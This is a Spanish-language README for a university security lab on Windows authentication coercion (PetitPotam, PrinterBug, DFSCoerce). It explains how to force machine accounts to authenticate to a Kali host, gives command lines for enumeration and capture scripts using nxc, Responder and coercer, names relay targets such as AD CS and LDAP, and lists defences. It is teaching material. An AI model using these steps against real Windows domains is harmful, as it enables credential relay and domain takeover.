# Coerción de autenticación (PetitPotam, PrinterBug, DFSCoerce...)

**En la asignatura:** Tema 4.3, teoría de coerción; es la pieza que usa el ejercicio
[ESC8](../adcs-esc8/) (paso D). Este laboratorio la practica sola: comprobar qué métodos responde cada equipo
y ver llegar la autenticación del equipo a Kali.

## La idea
Varios servicios RPC de Windows (MS-EFSR o PetitPotam, MS-RPRN o PrinterBug, MS-DFSNM o DFSCoerce...) permiten
pedirle a un equipo que acceda a una ruta que tú eliges, `\\<IP_KALI>\x`. El equipo se autentica entonces
contra Kali **con su cuenta de equipo** (`WS02$`, `DC01$`). Basta un usuario cualquiera del dominio.

Lo que se haga con esa autenticación depende de a dónde se retransmita:
- a la inscripción web de AD CS: un certificado del equipo ([adcs-esc8](../adcs-esc8/));
- a LDAP: hace falta que llegue por **HTTP**, no por SMB ([webclient-takeover](../webclient-takeover/));
- al mismo equipo del que sale: **no funciona**.

## Laboratorio
DC01, WS02 y Kali. Sin preparación: es la configuración por defecto de Windows sin parchear (la de la ISO).

## Scripts
| Script | Dónde | Qué hace |
|---|---|---|
| `enumerate.sh` | Kali | `nxc -M coerce_plus` contra WS02 y DC01: qué métodos responden |
| `exploit.sh` | Kali | Responder escuchando y `coercer` contra el equipo elegido: llega el NetNTLMv2 de su cuenta de equipo |

```bash
./enumerate.sh <tu_nombre>1 '<pass>' <IP_WS02> <IP_KALI>
./exploit.sh   <tu_nombre>1 '<pass>' <IP_WS02> <IP_KALI>
```
El hash de una cuenta de equipo **no se rompe** (contraseña aleatoria de 120 caracteres): solo sirve para
retransmitirlo. Aquí se captura para ver que la coerción funciona.

## Defensa
Parches de las vías de coerción, Print Spooler apagado donde no haga falta (sobre todo en los DC), EPA y
firma SMB/LDAP para que el relay falle, y vigilar autenticaciones de cuentas de equipo hacia equipos que no
son DC (4624 tipo 3).
